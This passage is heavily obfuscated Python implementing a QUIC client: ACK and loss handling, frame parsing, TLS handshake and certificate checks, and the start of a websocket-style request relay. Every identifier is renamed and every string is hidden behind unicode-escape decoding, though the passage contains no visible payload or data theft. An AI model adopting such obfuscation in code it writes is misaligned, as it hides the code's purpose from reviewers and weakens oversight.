            O0_var_1439 = any((O0_var_1438[codecs.decode('\\u0070\\u006e', 'unicode_escape')] >= O0_var_1434[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] and O0_var_1438[codecs.decode('\\u0070\\u006e', 'unicode_escape')] < O0_var_1434[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1434[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] for O0_var_1434 in O0_var_1429))
            if not O0_var_1439:
                O0_var_1435.append(O0_var_1438)
                continue
            O0_var_1436 += O0_var_1438[codecs.decode('\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')]
            if O0_var_1438[codecs.decode('\\u0070\\u006e', 'unicode_escape')] == O0_var_1433 and O0_var_1438[codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0061\\u006e\\u0073\\u006d\\u0069\\u0074\\u0074\\u0065\\u0064', 'unicode_escape')] is not True:
                O0_var_1437 = O0_var_1430 - O0_var_1438[codecs.decode('\\u0074\\u0069\\u006d\\u0065', 'unicode_escape')] - min(O0_var_1431, self.peer_max_ack_delay)
            if O0_var_1438[codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')]:
                self.crypto_send[O0_var_1428].ack(O0_var_1438[codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')][codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')], O0_var_1438[codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')][codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')], False)
            for O0_var_1440 in O0_var_1438[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073', 'unicode_escape')]:
                O0_var_1440[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].send.ack(O0_var_1440[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')], O0_var_1440[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')], O0_var_1440[codecs.decode('\\u0066\\u0069\\u006e', 'unicode_escape')])
        O0_var_1441, O0_var_1442 = ([], [])
        for O0_var_1438 in O0_var_1435:
            if O0_var_1433 - O0_var_1438[codecs.decode('\\u0070\\u006e', 'unicode_escape')] >= self.k_packet_threshold:
                O0_var_1442.append(O0_var_1438)
            else:
                O0_var_1441.append(O0_var_1438)
        self.in_flight[O0_var_1428] = O0_var_1441
        if O0_var_1436:
            if O0_var_1437 is not None and O0_var_1437 > 0:
                self._record_rtt_sample(O0_var_1437)
            self.on_send_progress()
            self._grow_window(O0_var_1436)
        for O0_var_1438 in O0_var_1442:
            self._return_lost(O0_var_1428, O0_var_1438)
        if O0_var_1442:
            self._on_loss(O0_var_1428)
        if O0_var_1428 == QUIC_EPOCH_APPLICATION and len(O0_var_1441) < len(O0_var_1432):
            self._confirm_handshake()

    def _grow_window(self, O0_var_1443):
        if self.congestion_window < self.slow_start_threshold:
            self.congestion_window += O0_var_1443
        else:
            self.congestion_window += max(1, self.max_packet * O0_var_1443 // self.congestion_window)
        self.congestion_window = min(self.congestion_window, self.max_window)

    def _handle_frames(self, O0_var_1444, O0_var_1445):
        O0_var_1446 = 0
        while O0_var_1446 < len(O0_var_1444):
            O0_var_1447 = O0_var_1444[O0_var_1446]
            O0_var_1446 += 1
            if O0_var_1447 in (QUIC_FRAME[codecs.decode('\\u0070\\u0061\\u0064\\u0064\\u0069\\u006e\\u0067', 'unicode_escape')], QUIC_FRAME[codecs.decode('\\u0070\\u0069\\u006e\\u0067', 'unicode_escape')]):
                continue
            if O0_var_1447 in (QUIC_FRAME[codecs.decode('\\u0061\\u0063\\u006b', 'unicode_escape')], QUIC_FRAME[codecs.decode('\\u0061\\u0063\\u006b\\u005f\\u0065\\u0063\\u006e', 'unicode_escape')]):
                O0_var_1448 = {codecs.decode('\\u0062\\u0075\\u0066\\u0066\\u0065\\u0072', 'unicode_escape'): O0_var_1444, codecs.decode('\\u0070\\u006f\\u0073', 'unicode_escape'): O0_var_1446, codecs.decode('\\u006e\\u0075\\u006d\\u0062\\u0065\\u0072', 'unicode_escape'): lambda r: self._reader_number(r)}
                O0_var_1449 = _quic_ranges_from_ack(O0_var_1448)
                O0_var_1446 = O0_var_1448[codecs.decode('\\u0070\\u006f\\u0073', 'unicode_escape')]
                if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u0061\\u0063\\u006b\\u005f\\u0065\\u0063\\u006e', 'unicode_escape')]:
                    for O0_var_1450 in range(3):
                        O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                        O0_var_1446 += O0_var_1451[1]
                self._apply_ack(O0_var_1445, O0_var_1449)
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')]:
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1452, O0_var_1446 = (O0_var_1451[0], O0_var_1446 + O0_var_1451[1])
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1453, O0_var_1446 = (O0_var_1451[0], O0_var_1446 + O0_var_1451[1])
                if len(O0_var_1444) - O0_var_1446 < O0_var_1453:
                    return
                O0_var_1454 = self.tls_offsets[O0_var_1445].accept(O0_var_1452, O0_var_1444[O0_var_1446:O0_var_1446 + O0_var_1453])
                O0_var_1446 += O0_var_1453
                if O0_var_1454:
                    self._consume_tls(O0_var_1445, O0_var_1454)
                continue
            if O0_var_1447 & 248 == QUIC_FRAME[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')]:
                O0_var_1455 = O0_var_1447 & 7
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1456, O0_var_1446 = (O0_var_1451[0], O0_var_1446 + O0_var_1451[1])
                O0_var_1457 = bool(O0_var_1455 & 2)
                O0_var_1458 = bool(O0_var_1455 & 4)
                O0_var_1459 = bool(O0_var_1455 & 1)
                O0_var_1460 = 0
                if O0_var_1458:
                    O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                    O0_var_1460, O0_var_1446 = (O0_var_1451[0], O0_var_1446 + O0_var_1451[1])
                O0_var_1453 = len(O0_var_1444) - O0_var_1446
                if O0_var_1457:
                    O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                    O0_var_1453, O0_var_1446 = (O0_var_1451[0], O0_var_1446 + O0_var_1451[1])
                if len(O0_var_1444) - O0_var_1446 < O0_var_1453:
                    return
                self._deliver_stream(O0_var_1456, O0_var_1460, O0_var_1444[O0_var_1446:O0_var_1446 + O0_var_1453], O0_var_1459)
                O0_var_1446 += O0_var_1453
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape')]:
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                self.peer_max_data = max(self.peer_max_data, O0_var_1451[0])
                O0_var_1446 += O0_var_1451[1]
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape')]:
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1456, O0_var_1446 = (O0_var_1451[0], O0_var_1446 + O0_var_1451[1])
                O0_var_1461 = self.streams.get(O0_var_1456)
                if O0_var_1461 is not None:
                    O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                    O0_var_1461.peer_limit = max(O0_var_1461.peer_limit, O0_var_1451[0])
                    O0_var_1446 += O0_var_1451[1]
                else:
                    O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                    O0_var_1446 += O0_var_1451[1]
                continue
            if O0_var_1447 in (QUIC_FRAME[codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073\\u005f\\u0062\\u0069\\u0064\\u0069', 'unicode_escape')], QUIC_FRAME[codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073\\u005f\\u0075\\u006e\\u0069', 'unicode_escape')]):
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1446 += O0_var_1451[1]
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u006e\\u0065\\u0077\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u005f\\u0069\\u0064', 'unicode_escape')]:
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1446 += O0_var_1451[1]
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1446 += O0_var_1451[1]
                O0_var_1462 = O0_var_1444[O0_var_1446]
                O0_var_1446 += 1
                if len(O0_var_1444) - O0_var_1446 < O0_var_1462 + 16:
                    return
                O0_var_1446 += O0_var_1462 + 16
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u0072\\u0065\\u0074\\u0069\\u0072\\u0065\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u005f\\u0069\\u0064', 'unicode_escape')]:
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1446 += O0_var_1451[1]
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u005f\\u0063\\u0068\\u0061\\u006c\\u006c\\u0065\\u006e\\u0067\\u0065', 'unicode_escape')]:
                if len(O0_var_1444) - O0_var_1446 < 8:
                    return
                O0_var_1463 = O0_var_1444[O0_var_1446:O0_var_1446 + 8]
                O0_var_1446 += 8
                self._queue_one_off_frame(bytes([QUIC_FRAME[codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u005f\\u0072\\u0065\\u0073\\u0070\\u006f\\u006e\\u0073\\u0065', 'unicode_escape')]]) + O0_var_1463, O0_var_1445)
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u0070\\u0061\\u0074\\u0068\\u005f\\u0072\\u0065\\u0073\\u0070\\u006f\\u006e\\u0073\\u0065', 'unicode_escape')]:
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u005f\\u0064\\u006f\\u006e\\u0065', 'unicode_escape')]:
                self._confirm_handshake()
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u0072\\u0065\\u0073\\u0065\\u0074\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')]:
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1456, O0_var_1446 = (O0_var_1451[0], O0_var_1446 + O0_var_1451[1])
                for O0_var_1450 in range(2):
                    O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                    O0_var_1446 += O0_var_1451[1]
                O0_var_1461 = self.streams.get(O0_var_1456)
                if O0_var_1461 is not None:
                    O0_var_1461.reset = True
                    self.on_stream_end(O0_var_1461)
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u0073\\u0074\\u006f\\u0070\\u005f\\u0073\\u0065\\u006e\\u0064\\u0069\\u006e\\u0067', 'unicode_escape')]:
                for O0_var_1450 in range(2):
                    O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                    O0_var_1446 += O0_var_1451[1]
                continue
            if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u006e\\u0065\\u0077\\u005f\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape')]:
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1453, O0_var_1446 = (O0_var_1451[0], O0_var_1446 + O0_var_1451[1])
                self.peer_token = bytes(O0_var_1444[O0_var_1446:O0_var_1446 + O0_var_1453])
                O0_var_1446 += O0_var_1453
                continue
            if O0_var_1447 in (QUIC_FRAME[codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0070\\u006f\\u0072\\u0074\\u005f\\u0063\\u006c\\u006f\\u0073\\u0065', 'unicode_escape')], QUIC_FRAME[codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u005f\\u0063\\u006c\\u006f\\u0073\\u0065', 'unicode_escape')]):
                O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                O0_var_1464, O0_var_1446 = (O0_var_1451[0], O0_var_1446 + O0_var_1451[1])
                if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0070\\u006f\\u0072\\u0074\\u005f\\u0063\\u006c\\u006f\\u0073\\u0065', 'unicode_escape')]:
                    O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                    O0_var_1446 += O0_var_1451[1]
                O0_var_1465 = O0_var_1444[O0_var_1446:].decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape')) if O0_var_1446 < len(O0_var_1444) else codecs.decode('', 'unicode_escape')
                self._fail(codecs.decode('\\u0070\\u0065\\u0065\\u0072\\u0020\\u0063\\u006c\\u006f\\u0073\\u0065\\u0064\\u0020\\u0063\\u006f\\u0064\\u0065\\u003d\\u0025\\u0064\\u0020\\u0072\\u0065\\u0061\\u0073\\u006f\\u006e\\u003d\\u0025\\u0073', 'unicode_escape') % (O0_var_1464, O0_var_1465))
                return
            if O0_var_1447 in (QUIC_FRAME[codecs.decode('\\u0064\\u0061\\u0074\\u0061\\u0067\\u0072\\u0061\\u006d', 'unicode_escape')], QUIC_FRAME[codecs.decode('\\u0064\\u0061\\u0074\\u0061\\u0067\\u0072\\u0061\\u006d\\u005f\\u006c\\u0065\\u006e', 'unicode_escape')]):
                O0_var_1453 = len(O0_var_1444) - O0_var_1446
                if O0_var_1447 == QUIC_FRAME[codecs.decode('\\u0064\\u0061\\u0074\\u0061\\u0067\\u0072\\u0061\\u006d\\u005f\\u006c\\u0065\\u006e', 'unicode_escape')]:
                    O0_var_1451 = O0_fn_33(O0_var_1444, O0_var_1446)
                    O0_var_1453, O0_var_1446 = (O0_var_1451[0], O0_var_1446 + O0_var_1451[1])
                if len(O0_var_1444) - O0_var_1446 < O0_var_1453:
                    return
                O0_var_1446 += O0_var_1453
                continue
            self._fail(codecs.decode('\\u0075\\u006e\\u0068\\u0061\\u006e\\u0064\\u006c\\u0065\\u0064\\u0020\\u0051\\u0055\\u0049\\u0043\\u0020\\u0066\\u0072\\u0061\\u006d\\u0065\\u0020\\u0074\\u0079\\u0070\\u0065\\u0020\\u0025\\u0023\\u0078', 'unicode_escape') % O0_var_1447)
            return

    def _reader_number(self, O0_var_1466):
        O0_var_1467 = O0_fn_33(O0_var_1466[codecs.decode('\\u0062\\u0075\\u0066\\u0066\\u0065\\u0072', 'unicode_escape')], O0_var_1466[codecs.decode('\\u0070\\u006f\\u0073', 'unicode_escape')])
        if O0_var_1467 is None:
            raise ValueError(codecs.decode('\\u0074\\u0072\\u0075\\u006e\\u0063\\u0061\\u0074\\u0065\\u0064\\u0020\\u0051\\u0055\\u0049\\u0043\\u0020\\u0076\\u0061\\u0072\\u0069\\u006e\\u0074', 'unicode_escape'))
        O0_var_1466[codecs.decode('\\u0070\\u006f\\u0073', 'unicode_escape')] += O0_var_1467[1]
        return O0_var_1467[0]

    def _queue_one_off_frame(self, O0_var_1468, O0_var_1469):
        self.ack_pending[O0_var_1469] = True
        self.pending_one_off.append({codecs.decode('\\u0065\\u0070\\u006f\\u0063\\u0068', 'unicode_escape'): O0_var_1469, codecs.decode('\\u0066\\u0072\\u0061\\u006d\\u0065', 'unicode_escape'): O0_var_1468})

    def _deliver_stream(self, O0_var_1470, O0_var_1471, O0_var_1472, O0_var_1473):
        O0_var_1474 = self.streams.get(O0_var_1470)
        if O0_var_1474 is None:
            O0_var_1474 = QuicStream(self, O0_var_1470, codecs.decode('\\u0072\\u0065\\u006d\\u006f\\u0074\\u0065', 'unicode_escape') if O0_var_1470 & 1 else codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'))
            self.streams[O0_var_1470] = O0_var_1474
            self.on_stream(O0_var_1474)
        O0_var_1475 = O0_var_1474.receiver.accept(O0_var_1471, O0_var_1472)
        if O0_var_1475:
            O0_var_1474.recv += O0_var_1475
            self.consumed_total += len(O0_var_1475)
            if self.local_max_data - self.consumed_total < self.receive_window / 2:
                self.local_max_data = self.consumed_total + self.receive_window
                self.credit_max_data = True
            if O0_var_1474.local_limit - len(O0_var_1474.recv) < self.receive_window / 2:
                O0_var_1474.local_limit = len(O0_var_1474.recv) + self.receive_window
                if O0_var_1474 not in self.credit_ready:
                    self.credit_ready.append(O0_var_1474)
            self.on_stream_data(O0_var_1474, O0_var_1475)
            self._tick()
        if O0_var_1473 and (not O0_var_1474.ended) and (O0_var_1474.receiver.contiguous == len(O0_var_1474.recv)):
            O0_var_1474.ended = True
            self.on_stream_end(O0_var_1474)

    def _consume_tls(self, O0_var_1476, O0_var_1477):
        if O0_var_1476 == QUIC_EPOCH_APPLICATION:
            return
        if O0_var_1476 == QUIC_EPOCH_INITIAL and self.tls.state == codecs.decode('\\u0061\\u0077\\u0061\\u0069\\u0074\\u0069\\u006e\\u0067\\u002d\\u0073\\u0065\\u0072\\u0076\\u0065\\u0072\\u002d\\u0068\\u0065\\u006c\\u006c\\u006f', 'unicode_escape'):
            self.server_hello += O0_var_1477
            try:
                O0_var_1478 = self.tls.server_hello_complete(self.server_hello)
                if O0_var_1478 is None:
                    return
                self.server_hello = b''
                O0_var_1479 = self.tls.handle_server_hello(O0_var_1478)
            except Exception as exc:
                self._fail(codecs.decode('\\u0073\\u0065\\u0072\\u0076\\u0065\\u0072\\u0020\\u0068\\u0065\\u006c\\u006c\\u006f\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % exc)
                return
            self.keys[QUIC_EPOCH_HANDSHAKE] = O0_var_1479
            self.log.debug(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0073\\u0065\\u0072\\u0076\\u0065\\u0072\\u0020\\u0068\\u0065\\u006c\\u006c\\u006f\\u0020\\u0072\\u0065\\u0063\\u0065\\u0069\\u0076\\u0065\\u0064\\u002c\\u0020\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u0020\\u006b\\u0065\\u0079\\u0073\\u0020\\u0069\\u006e\\u0073\\u0074\\u0061\\u006c\\u006c\\u0065\\u0064', 'unicode_escape'))
            return
        self.handshake_bytes += O0_var_1477
        self._pump_handshake_messages()

    def _pump_handshake_messages(self):
        while len(self.handshake_bytes) >= 4:
            O0_var_1480 = 4 + int.from_bytes(self.handshake_bytes[1:4], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
            if len(self.handshake_bytes) < O0_var_1480:
                return
            O0_var_1481 = self.handshake_bytes[:O0_var_1480]
            self.handshake_bytes = self.handshake_bytes[O0_var_1480:]
            try:
                O0_var_1482 = self.tls.handle_handshake_message(O0_var_1481)
            except Exception as exc:
                self._fail(codecs.decode('\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u0020\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % exc)
                return
            if self.tls.remote_parameters is not None and self.remote_parameters is None:
                self.remote_parameters = self.tls.remote_parameters
                O0_var_1483 = self.remote_parameters
                self.peer_max_data = O0_var_1483.get(QUIC_PARAM[codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape')], 0)
                self.peer_stream_remote = O0_var_1483.get(QUIC_PARAM[codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061\\u005f\\u0062\\u0069\\u0064\\u0069\\u005f\\u0072\\u0065\\u006d\\u006f\\u0074\\u0065', 'unicode_escape')], 0)
                self.peer_stream_local = O0_var_1483.get(QUIC_PARAM[codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061\\u005f\\u0062\\u0069\\u0064\\u0069\\u005f\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')], 0)
                self.peer_max_ack_delay = min(O0_var_1483.get(QUIC_PARAM[codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0061\\u0063\\u006b\\u005f\\u0064\\u0065\\u006c\\u0061\\u0079', 'unicode_escape')], 25), 100)
            if O0_var_1482 is not None:
                if self.verify_certificate:
                    O0_var_1484 = O0_fn_38(self.tls.leaf_cert)
                    if O0_var_1484:
                        self._fail(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0063\\u0065\\u0072\\u0074\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0065\\u0020\\u0076\\u0065\\u0072\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020', 'unicode_escape') + O0_var_1484)
                        return
                self.keys[QUIC_EPOCH_APPLICATION] = {codecs.decode('\\u0073\\u0065\\u006e\\u0064', 'unicode_escape'): O0_var_1482[codecs.decode('\\u0073\\u0065\\u006e\\u0064', 'unicode_escape')], codecs.decode('\\u0072\\u0065\\u0063\\u0076', 'unicode_escape'): O0_var_1482[codecs.decode('\\u0072\\u0065\\u0063\\u0076', 'unicode_escape')]}
                self.app_recv_gens = [{codecs.decode('\\u006b\\u0065\\u0079\\u0073', 'unicode_escape'): O0_var_1482[codecs.decode('\\u0072\\u0065\\u0063\\u0076', 'unicode_escape')], codecs.decode('\\u0070\\u0068\\u0061\\u0073\\u0065', 'unicode_escape'): 0}]
                self.app_send_keys[0] = O0_var_1482[codecs.decode('\\u0073\\u0065\\u006e\\u0064', 'unicode_escape')]
                self.crypto_send[QUIC_EPOCH_HANDSHAKE].append(O0_var_1482[codecs.decode('\\u0066\\u0069\\u006e\\u0069\\u0073\\u0068\\u0065\\u0064', 'unicode_escape')], False)
                self.handshake_complete = True
                if not O0_var_1482[codecs.decode('\\u0076\\u0065\\u0072\\u0069\\u0066\\u0069\\u0065\\u0064', 'unicode_escape')]:
                    self.log.warning(codecs.decode('\\u0073\\u0065\\u0072\\u0076\\u0065\\u0072\\u0020\\u0046\\u0069\\u006e\\u0069\\u0073\\u0068\\u0065\\u0064\\u0020\\u0076\\u0065\\u0072\\u0069\\u0066\\u0079\\u005f\\u0064\\u0061\\u0074\\u0061\\u0020\\u006d\\u0069\\u0073\\u006d\\u0061\\u0074\\u0063\\u0068', 'unicode_escape'))
                self.log.debug(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u0020\\u0063\\u006f\\u006d\\u0070\\u006c\\u0065\\u0074\\u0065\\u0020\\u0061\\u006c\\u0070\\u006e\\u003d\\u0025\\u0073', 'unicode_escape'), self.tls.negotiated_alpn or codecs.decode('\\u003f', 'unicode_escape'))
                if self.handshake_event is not None:
                    self.handshake_event.set()
                self.on_ready()
                return

    def _fail(self, message):
        if self.closed:
            return
        self.log.debug(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0063\\u006c\\u006f\\u0073\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), message)
        self._finish(OSError(message))

    def _finish(self, O0_var_1485):
        if self.closed:
            return
        self.closed = str(O0_var_1485) if O0_var_1485 else codecs.decode('\\u0063\\u006c\\u006f\\u0073\\u0065\\u0064', 'unicode_escape')
        if self.sock is not None:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None
        if not self.handshake_complete and self.handshake_event is not None:
            self.handshake_event.set()
        else:
            self.on_close(O0_var_1485)

def O0_fn_39(headers, name):
    return [O0_var_1487 for O0_var_1486, O0_var_1487 in headers if O0_var_1486.lower() == name]

def O0_fn_40(connect):
    O0_var_1488 = {}
    O0_var_1489 = []
    for O0_var_1490, O0_var_1491 in connect[codecs.decode('\\u006d\\u0065\\u0074\\u0061\\u0064\\u0061\\u0074\\u0061', 'unicode_escape')]:
        if QUIC_META_HEADER in O0_var_1490:
            O0_var_1492 = O0_var_1490.split(codecs.decode('\\u003a', 'unicode_escape'))
            if len(O0_var_1492) != 2:
                raise ValueError(codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0020\\u004b\\u0065\\u0079\\u003a\\u0020\\u0025\\u0073\\u0020\\u006d\\u0061\\u006c\\u0066\\u006f\\u0072\\u006d\\u0065\\u0064', 'unicode_escape') % O0_var_1490)
            O0_var_1489.append((O0_var_1492[1], O0_var_1491))
        else:
            O0_var_1488[O0_var_1490] = O0_var_1491
    O0_var_1493 = connect[codecs.decode('\\u0064\\u0065\\u0073\\u0074', 'unicode_escape')]
    try:
        O0_var_1494 = urlsplit(connect[codecs.decode('\\u0064\\u0065\\u0073\\u0074', 'unicode_escape')])
        O0_var_1493 = O0_var_1494.path + (codecs.decode('\\u003f', 'unicode_escape') + O0_var_1494.query if O0_var_1494.query else codecs.decode('', 'unicode_escape'))
    except ValueError:
        O0_var_1493 = connect[codecs.decode('\\u0064\\u0065\\u0073\\u0074', 'unicode_escape')]
    O0_var_1495 = O0_fn_39(O0_var_1489, codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'))
    O0_var_1496 = codecs.decode('\\u0063\\u0068\\u0075\\u006e\\u006b\\u0065\\u0064', 'unicode_escape') in codecs.decode('\\u002c', 'unicode_escape').join(O0_fn_39(O0_var_1489, codecs.decode('\\u0074\\u0072\\u0061\\u006e\\u0073\\u0066\\u0065\\u0072\\u002d\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'))).lower()
    O0_var_1497 = int(O0_var_1495[0]) if O0_var_1495 and O0_var_1495[0].isdigit() else None
    return {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): connect[codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')], codecs.decode('\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape'): O0_var_1488.get(QUIC_META_METHOD, codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape')), codecs.decode('\\u0068\\u006f\\u0073\\u0074', 'unicode_escape'): O0_var_1488.get(QUIC_META_HOST, codecs.decode('', 'unicode_escape')), codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): O0_var_1493 if O0_var_1493.startswith(codecs.decode('\\u002f', 'unicode_escape')) else codecs.decode('\\u002f', 'unicode_escape') + O0_var_1493, codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073', 'unicode_escape'): O0_var_1489, codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u005f\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1497, codecs.decode('\\u0062\\u006f\\u0064\\u0079\\u006c\\u0065\\u0073\\u0073', 'unicode_escape'): not O0_var_1496 and O0_var_1497 is None}

def O0_fn_41(O0_var_1498):
    request = O0_var_1498[codecs.decode('\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape')]
    if request[codecs.decode('\\u0062\\u006f\\u0064\\u0079\\u006c\\u0065\\u0073\\u0073', 'unicode_escape')]:
        return True
    if O0_var_1498[codecs.decode('\\u0065\\u006e\\u0064\\u0065\\u0064', 'unicode_escape')]:
        return True
    return request[codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u005f\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] is not None and len(O0_var_1498[codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape')]) >= request[codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u005f\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')]

class QuicWebsocketRelay:

    def __init__(self, O0_var_1499, O0_var_1500, request, O0_var_1501, O0_var_1502):
        self.session = O0_var_1499
        self.state = O0_var_1500
        self.request = request
        self.origin = O0_var_1501
        self.log = O0_var_1502
        self.incoming = queue.Queue()
        self.stopped = threading.Event()
        self.sock = None

    def feed(self, O0_var_1503):
        self.incoming.put(O0_var_1503)

    def stop(self):
        self.stopped.set()
        O0_var_1504 = self.sock
        if O0_var_1504 is not None:
            try:
                O0_var_1504.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            try:
